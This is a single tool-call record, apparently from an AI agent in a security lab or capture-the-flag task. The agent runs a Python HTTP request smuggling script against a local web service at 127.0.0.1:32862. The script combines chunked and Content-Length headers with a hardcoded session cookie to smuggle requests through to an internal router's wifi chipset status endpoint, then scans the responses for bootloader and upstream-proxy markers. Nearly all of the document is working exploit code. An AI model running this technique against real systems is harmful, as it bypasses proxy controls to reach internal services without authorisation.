# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket,time,re\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\ndef smug_capture(inner, outer='/'):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST {outer} HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.5)\n    s.sendall(b'GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n')\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close(); return buf\ntargets=[\n 'GET http://internal.router/devices/wifi_chipset/status HTTP/1.1\\r\\nHost: internal.router\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n 'GET /devices/wifi_chipset/status HTTP/1.1\\r\\nHost: internal.router:8001\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n 'GET http://127.0.0.1:8001/devices/wifi_chipset/status HTTP/1.1\\r\\nHost: internal.router\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n]\nfor t in targets:\n    b=smug_capture(t)\n    starts=[m.start() for m in re.finditer(rb'HTTP/1\\.1 \\d{3}', b)]\n    out=[]\n    for j,st in enumerate(starts):\n        e=starts[j+1] if j+1\u003clen(starts) else len(b)\n        c=b[st:e]\n        tag=c[:15].decode()\n        if b'Bootloader' in c: tag+=' BOOTLOADER'\n        if b'X-Upstream-Proxy' in c[:400]: tag+=' UPSTREAM'\n        out.append(tag)\n    print(t.split(' HTTP')[0], out)\nEOF"},"identifier":"smuggle_absform_internal"}
```

